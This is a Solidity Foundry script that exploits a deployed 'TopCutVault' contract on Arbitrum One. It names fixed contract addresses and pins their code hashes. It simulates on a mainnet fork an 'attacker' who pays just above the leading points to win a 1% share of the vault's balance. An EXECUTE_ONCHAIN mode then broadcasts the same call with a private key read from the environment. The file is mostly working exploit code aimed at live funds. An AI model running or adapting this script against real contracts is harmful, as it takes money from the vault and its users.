// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface ITopCutVault {
    function updatePoints(address _trader, uint256 _refID) external payable;
    function loyaltyPointsLeader() external view returns (address);
    function leadingPoints() external view returns (uint256);
    function nextDistributionTime() external view returns (uint256);
    function loyaltyPoints(address) external view returns (uint256);
    function AFFILIATE_NFT() external view returns (address);
}

contract EX164Script is Script {
    address constant VAULT = 0x3cfc3CBA1B4aAF969057F590D23efe46848F4270;
    address constant NFT = 0xFbEc13381B63E811538F63177CfD2B5FF925e88b;
    uint256 constant EXPECTED_CHAIN_ID = 42161;
    uint256 constant DEFAULT_FORK_BLOCK = 536381573;
    bytes32 constant VAULT_CODEHASH = 0x37c5332666d3413aab82e7eaa2d9bb6c20878a1ba4bf0c63ce84008654def070;
    bytes32 constant NFT_CODEHASH = 0x03830eb9b4033bcd32bb808c6f95cd26ee8340977f543221c21b23fa1e1bc46e;

    function _validateCode() internal view {
        require(block.chainid == EXPECTED_CHAIN_ID, "wrong chain: need Arbitrum One 42161");
        require(address(VAULT).codehash == VAULT_CODEHASH, "TopCutVault runtime code changed");
        require(address(NFT).codehash == NFT_CODEHASH, "TopCutNFT runtime code changed");
        require(ITopCutVault(VAULT).AFFILIATE_NFT() == NFT, "affiliate NFT mismatch");
    }

    function run() external {
        bool execute = vm.envOr("EXECUTE_ONCHAIN", false);
        if (!execute) {
            string memory rpc = vm.envOr("RPC_URL", string("https://arb1.arbitrum.io/rpc"));
            uint256 forkBlock = vm.envOr("FORK_BLOCK", DEFAULT_FORK_BLOCK);
            vm.createSelectFork(rpc, forkBlock);
            _validateCode();
            uint256 due = ITopCutVault(VAULT).nextDistributionTime();
            require(due > 0, "nextDistributionTime zero");
            console2.log("fork block", block.number);
            console2.log("fork timestamp", block.timestamp);
            console2.log("nextDistributionTime", due);
            console2.log("vault balance wei", address(VAULT).balance);
            console2.log("leadingPoints wei", ITopCutVault(VAULT).leadingPoints());
            console2.log("NFT totalSupply", IERC721Like(NFT).totalSupply());
            if (block.timestamp < due) vm.warp(due);
            address attacker = vm.envOr("SIM_ATTACKER", address(0xBEEF));
            vm.deal(attacker, 1 ether);
            uint256 payment = ITopCutVault(VAULT).leadingPoints() + 1;
            uint256 reward = (address(VAULT).balance + payment) / 100;
            uint256 before = attacker.balance;
            vm.prank(attacker);
            ITopCutVault(VAULT).updatePoints{value: payment}(attacker, 0);
            uint256 net = attacker.balance - before;
            require(net == reward - payment && net > 0, "simulation did not produce expected net");
            console2.log("SIMULATION payment wei", payment);
            console2.log("SIMULATION reward wei", reward);
            console2.log("SIMULATION net wei", net);
            console2.log("SIMULATION net positive; gate must be open at broadcast time");
        } else {
            _validateCode();
            uint256 due = ITopCutVault(VAULT).nextDistributionTime();
            require(block.timestamp >= due, "ABORT: gate not open; wait for block.timestamp >= nextDistributionTime");
            uint256 payment = ITopCutVault(VAULT).leadingPoints() + 1;
            uint256 vaultBal = address(VAULT).balance;
            require(vaultBal > 0, "ABORT: vault balance zero");
            uint256 reward = (vaultBal + payment) / 100;
            require(reward > payment, "ABORT: expected reward does not exceed payment");
            uint256 pk = vm.envUint("PRIVATE_KEY");
            address attacker = vm.addr(pk);
            require(attacker != address(0), "bad key");
            vm.startBroadcast(pk);
            ITopCutVault(VAULT).updatePoints{value: payment}(attacker, 0);
            vm.stopBroadcast();
            console2.log("BROADCAST updatePoints payment wei", payment);
            console2.log("Expected reward wei", reward);
            console2.log("Expected net wei", reward - payment);
        }
    }
}

interface IERC721Like {
    function totalSupply() external view returns (uint256);
}
